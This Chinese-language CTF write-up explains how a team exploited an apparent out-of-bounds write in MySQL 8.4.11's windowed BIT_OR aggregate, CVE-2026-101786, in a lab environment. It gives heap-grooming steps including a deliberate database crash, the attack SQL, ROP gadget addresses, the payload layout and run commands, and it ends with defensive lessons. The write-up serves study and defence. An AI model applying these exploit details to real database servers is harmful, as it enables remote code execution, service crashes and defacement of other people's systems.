# mysql-shop Writeup（队名：bxs）

> 题目：mysql-shop ｜ 旗帜：BW ｜ 环境：Debian 13.8 + docker-compose（MySQL 8.4.11 / nginx）
> 攻击机：192.168.100.128 ｜ 目标：192.168.100.123（80 / 3306）
> 结果：`http://192.168.100.123/` 主页被改写为 `pwned by bxs`（12 字节，无换行）
> 交付：`exp_bxs.py`（单文件、纯 Python3 标准库）、`exp_bxs_howto.md`（使用说明）、本文（wp）

---

## 1. 题目与入口

给到的信息只有三样：Web（80）、MySQL（3306）、以及一个只读账号：

```
player / lZUJxKcvFcB9g9PDLUxD227T
仅有 sample_store 库（readings、samples）的 SELECT 权限
```

站点与数据库跑在同一台 VM 的 docker-compose 里：

- `web`：nginx，`COPY index.html` 到 `/usr/share/nginx/html`，并把卷 `site` 挂到该目录；
- `db`：`mysql:8.4.11`，`restart: unless-stopped`，`site` 卷同时挂到 **`/srv/www`**；
- 卷 `deploy_site` 的宿主机目录为 `/var/lib/docker/volumes/deploy_site/_data`，
  其中 `index.html` 的属主是 mysql（uid 999）、权限 0777。

因此目标很明确：**不通过 Web 漏洞，而是从 mysqld 进程内部把 `/srv/www/index.html` 覆写掉**。
低权限 SQL 账号只能 SELECT，所以必须先拿到数据库进程内的任意代码执行。

侦察确认的关键配置（决定了后面的利用方式）：

```
thread_cache_size = 9        # one-thread-per-connection
max_connections    = 151
skip_name_resolve  = 1
secure_file_priv   = NULL
local_infile       = OFF
```

没有 FILE 权限、`secure_file_priv=NULL`，因此 `INTO OUTFILE` / `LOAD_FILE` 路线不通；
`local_infile=OFF`、无 SUPER，也无法走 `CREATE FUNCTION` / UDF。
剩下的入口就是 **8.4.11 的窗口聚合实现漏洞（CVE-2026-101786）**。

---

## 2. 漏洞原理：窗口 BIT_OR 的计数器数组长度错配

`BIT_OR` 作为窗口聚合（`OVER (...)`）时，`Item_sum_bit` 会为参数的每个字节位置维护一个
“位计数”结构（每个位置 64 字节 = 8 个 qword，qword *i* 对应字节的第 *i* 位）。
数组大小在 **PREPARE 阶段按参数元数据的 `max_length`** 分配：

- `PREPARE s FROM 'SELECT BIT_OR(?) OVER (...) ...'` 时，字符串参数的元数据
  `max_length = 511`，于是服务器在 `this+0x198` 处预留
  `511 × 64 = 0x7FC0` 字节的计数器数组；数组末尾 `end = this+0x8158`。
- `EXECUTE s USING @x` 时，`@x` 的实际长度可以是 **1024**。窗口函数按真实字节数
  逐个位置遍历，索引 511…1023 全部越过数组末尾——**越界读写**。

越界的第一个计数器 `counter[511]` 正好落在 `end` 处，而那里是相邻 `Item` 对象的头部：
其 `next` 指针（`rbx+0x28`）恰好覆盖 `counter[511]` 的 qword 5。

我们让 `@x[511] = 0x20`（只有 bit 5 置位），其 512 字节之后的 512 字节全为 0：

- 每个字节位置只对置位的 bit 递增；
- 只有位置 511 的 bit 5 会命中越界区，即 `counter[511].qword5` → 相邻 Item 的 `next`；
- 窗口帧覆盖 N 行，于是 **每行把 `next` 加 1**，N 行后：

```
next = NF0 + N
```

（`NF0` 是相邻 Item 原来的 `next` 值。）

### 清理阶段的控制流劫持

prepared statement 销毁/关闭连接时，Item 树按 `next` 链遍历释放：

```
rax = [rbx]          ; 取 vtable
rdi = rbx
call [rax+0x38]      ; 虚调用
rbx = [rbx+0x28]     ; 沿 next 前进
```

`next` 被加到 `NF0 + N` 后，`rbx` 指向 **堆上我们参数副本所在的位置**。
副本的前 512 字节就是伪造的 `Item`：

```
fake+0x00 : V          -> 指向 .data 的假 vtable
fake+0x08 : G          -> 真正的 pivot gadget
fake+0x10 : filler     （pivot 的 pop rbp 吃掉）
fake+0x18 : ROP 链 ...
```

`[V+0x38] = F`，F 内部 `mov rdi,rbx; ...; call *0x8(rbx)`，于是调用
`fake+0x8 = G`；G 执行 `push rbx; pop rsp`，栈被搬到参数副本上，开始执行 ROP。

---

## 3. 布局稳定性：为什么“同一个 N”能反复命中

第一版方案（参数长 512，N=155243）只在某一种 malloc arena 历史下成立：
换快照、重启容器、换客户端会话，N 就失效。演示要求“恢复快照后反复执行也稳定”，
所以必须把堆布局变成**逐字节确定**的。

最终方案（`exp_bxs.py`）做三件事：

1. **牺牲性崩溃换新进程**：先用一个极小的 N（1、17、1009、100003）触发一次清理
   非法落点，mysqld 崩溃；compose 的 `restart: unless-stopped` 会在数秒内拉起
   **全新的 mysqld 进程**，清除快照里历史连接留下的堆状态。
2. **真实登录探测就绪**：不能用裸 TCP 判断——容器重启期间 docker-proxy 仍会接受
   TCP 连接；必须完成一次真实 MySQL 登录 + `SELECT 1` 才算就绪。
3. **11 条空闲连接占满线程缓存**：`thread_cache_size=9`，崩溃后开 11 条空闲连接
   （9+2），攻击连接（第 12 条）必然拿到**全新的 pthread**，也就是**空的 malloc arena**。

在这个“新进程 + 新线程 + 空 arena”的前提下：

- EXECUTE 的参数被规范化为 1024 字节，会话 arena 中出现**两份参数副本**；
- 两份副本相对 `NF0` 的偏移固定为：

```
D1 = +160475 (0x272DB)   -> N_MAIN = 160475
D2 = +155216 (0x25E50)   -> N_ALT  = 155216
```

- 每行 +1，因此 `N=160475` 精确落到第一份副本的首字节，`N=155216` 落到第二份；
- 布局与客户端源 IP 字符串长度无关（实测 192.168.100.123 / .128 / .100 / 127.0.0.1 均一致）。

攻击 SQL（在攻击连接上按顺序执行）：

```sql
SELECT @@thread_cache_size;
SET SESSION query_alloc_block_size=65536;
SET SESSION cte_max_recursion_depth=500000;
PREPARE s FROM 'SELECT BIT_OR(?) OVER (ORDER BY a ROWS BETWEEN UNBOUNDED
  PRECEDING AND UNBOUNDED FOLLOWING) FROM (WITH RECURSIVE cte AS
  (SELECT 1 a UNION ALL SELECT a+1 FROM cte WHERE a<160475)
  SELECT a FROM cte) t LIMIT 1';
SET @x = UNHEX('<2048 个 hex 字符>');
EXECUTE s USING @x;
```

`query_alloc_block_size=65536` 让参数副本进入会话 arena 的大块区域；
递归 CTE 提供 160475 行（`cte_max_recursion_depth` 放宽到 500000）。
`LIMIT 1` 只限制最终结果行数，窗口帧仍然遍历全部 N 行。

---

## 4. ROP 链

所有地址取自靶机 mysqld 8.4.11（sha256 `b7fbad1d…`），均为非 PIE 的绝对地址：

| 符号 | 地址 | 作用 |
|---|---|---|
| `V` | `0x3f364d8` | 假 vtable；`[V+0x38] = F` |
| `F` | `0x11634a0` | `mov rdi,rbx; …; call *0x8(rbx)` → 调用 G |
| `G` | `0x126299d` | `push rbx; pop rsp; …; mov [rbx+0x90],edx; pop rdx;pop rbx;pop rbp; ret` |
| `POP_RDI/RSI/RDX/RCX/RBP` | `0x91971f / 0x92738b / 0x8c1a7f / 0x90ca18 / 0x8b3121` | 常规 pop;ret |
| `STORE` | `0xabd694` | `mov [rdi],rsi; ret` |
| `MOV_RDI_RAX` | `0x10b6c5e` | `mov rdi,rax; rep movsb; ret`（rcx=0，空操作） |
| `open64` | `0x8af0a0` | PLT |
| `write` | `0x8b2370` | PLT |
| `_exit` | `0x8b22b0` | PLT |
| BSS | `0x4500000 / 0x4500100` | 存放路径与内容 |

ROP 做的事：

1. 用 `STORE` 把 `/srv/www/index.html\0` 和 `pwned by bxs` 写进 .bss；
2. `open64("/srv/www/index.html", O_WRONLY|O_CREAT|O_TRUNC(=0x241), 0644)`；
3. `pop rcx; 0` + `mov rdi,rax; rep movsb; ret` 把 fd 搬到 `rdi`（rcx=0 保证不拷贝）；
4. `write(fd, "pwned by bxs", 12)`；
5. `_exit(0)` —— 干净退出，容器按 `restart: unless-stopped` 自动重启；
   文件已经落在 docker 卷里，与数据库重启无关。

注意 pivot gadget G 会在跳转后写 4 字节到 `fake+0x90`（即 ROP 链第 15 个 qword），
所以链的索引 14/15 固定插入 `pop rbp; 0xdeadbeefdeadbeef`，把被污染的槽位吃掉。

payload 布局（`build_payload()`，构建后自带 sha256 自校验）：

```
[0x000] V
[0x008] G
[0x010] 0x4141414141414141   (pop rbp 丢弃)
[0x018..0x1FF] ROP 链 + 0 填充
byte 511 = 0x20
[0x200..0x3FF] 全 0
```

参数总长 1024；sha256 固定为
`e314f8d12474e5a06a55f1f52917ed48e0a9ce9daa03e55c928c3a007ccb298e`，
若靶机 mysqld 构建不同会直接断言失败（不会盲打）。

---

## 5. 客户端：纯标准库 MySQL 协议

靶机/攻击机都不保证有 pymysql、cryptography 或 mysql 客户端，因此 `exp_bxs.py` 内置了
一个最小 MySQL 客户端：

- 解析 handshake v10、能力位、`caching_sha2_password`；
- 快速认证：`SHA256(password)` 与 `SHA256(SHA256(SHA256(password)) + nonce)` 异或；
- 完整认证：AuthMoreData `0x04` → 请求公钥（`0x02`）→ 用内置 DER 解析取 RSA `n,e`
  → OAEP(SHA1) 填充 → `pow(m,e,n)` → 发送；
- `COM_QUERY` 每次把包序号重置为 0（否则出现 “Got packets out of order”）；
- 结果集/OK/ERR 的最小解析，够用即可。

依赖为零：`python3 exp_bxs.py` 直接跑。

---

## 6. 执行流程（exp 内部）

```
1. GET http://<target>/，若已含 "pwned by bxs" 直接退出（可重复执行）；
2. ensure_db()：真实登录 + SELECT 1 轮询，等 mysqld 真正可用；
3. sacrifice()：小 N 触发崩溃，等 docker 拉起全新 mysqld；
4. 打开 11 条空闲连接（最多重试 60 秒）；
5. 新建攻击连接，执行 PREPARE / SET @x / EXECUTE（1024 字节参数）；
6. 关闭占位连接，轮询主页最多 12 秒；
7. 主 N 失败则自动用 N_ALT=155216 重来一遍；
8. 成功打印 "[+] 成功! http://…/ 已被改写"。
```

单次耗时约 4–6 秒（含一次崩溃重启）。

---

## 7. 验证记录

在靶机（快照「演示环境」及多种等价状态）上验证：

- 原始快照态 / 长运行态：成功（多次重复）；
- `docker-compose down -v && docker-compose up -d` 全新环境：成功；
- VM 内回环 `127.0.0.1`：成功；
- 源地址 `192.168.100.123`、`192.168.100.128`（模拟选手机）、`192.168.100.100`：均成功；
- 故意把主 N 改错：自动回退 `N=155216` 成功；
- 先后累计 13+ 次成功，主页均变为 12 字节的 `pwned by bxs`。

独立复核（协同 agent-77，不依赖本方案日志，直接进 guest 取证）：

- `/var/lib/docker/volumes/deploy_site/_data/index.html`：12 字节，mtime 12:01，
  `md5=bb35e3c5b24f05c9bc2705cadfbbb91e`，与 `printf 'pwned by bxs' | md5sum` 一致；
- guest 内 `curl http://127.0.0.1/`：`HTTP/1.1 200 OK`、`nginx/1.28.3`、`Content-Length: 12`；
- `curl http://192.168.100.123/` 与 `http://192.168.16.50/` 均返回 `pwned by bxs`；
- `docker exec deploy-web-1 cat /usr/share/nginx/html/index.html` → `pwned by bxs`；
- 源模板 `/home/debian/deploy/web/index.html` 仍是 508 字节未改（证明是运行期经 DB 落盘，
  不是重新 build 镜像）；
- `deploy-db-1` 崩溃日志中可辨认出 payload 查询（`/srv/www`、`index.html`、`pwned by`、`bxs` 片段）。

---

## 8. 复现步骤

攻击机（192.168.100.128）：

```bash
curl -s http://192.168.100.123/        # 确认站点可访问
python3 exp_bxs.py                     # 默认 192.168.100.123:3306
python3 exp_bxs.py 192.168.100.123 3306
curl -s http://192.168.100.123/        # pwned by bxs
```

演示流程：

1. 操作员恢复快照「演示环境」，确认主页可访问；
2. 选手机配置 192.168.100.128 / DNS 192.168.100.1，测试 80、3306 连通；
3. 执行 `python3 exp_bxs.py`，约 5 秒；
4. 刷新主页 → `pwned by bxs`；
5. 可重复执行（已 pwn 时直接退出，不会重复打崩数据库）。

兜底重置（约 1 分钟）：

```bash
cd ~/deploy && sudo docker-compose down -v && sudo docker-compose up -d
```

等数据库就绪后再次运行 exp 即可。

故障排查：

- “数据库不可达”：3306 未就绪，等待或按兜底步骤重启；
- “只建立了 N 个占位连接”：服务器正在重启，稍后重跑；
- 两次 N 都失败（极少见）：确认 3306 可登录、主页可访问，重跑一次；
- 旧方案（L=512 / N=155243 / `exp_bxs.sql`）对 arena 历史敏感，已弃用。

---

## 9. 防御与经验

- 参数化查询的**元数据长度**（PREPARE 时的 `max_length`）与 **EXECUTE 实际长度**
  必须一致校验；窗口聚合按实际字节遍历前应做边界检查；
- 聚合计数器数组应动态扩容/截断，而不是信任 PREPARE 时的静态估算；
- 数据库进程不应对 Web 根目录有写权限（本例 `/srv/www` 属主 mysql、0777 是致命配置）；
  Web 容器与 DB 容器不应共享可写卷；
- 最小权限：低权限账号虽然只有 SELECT，仍可通过数据库实现漏洞逃逸，
  因此 mysqld 需要及时打补丁（本例 8.4.11 的已知问题）；
- 演示/比赛环境的 `restart: unless-stopped` 反而帮助了攻击者获得干净进程，
  但也保证了服务可用性——稳定性设计正是建立在这一行为之上。
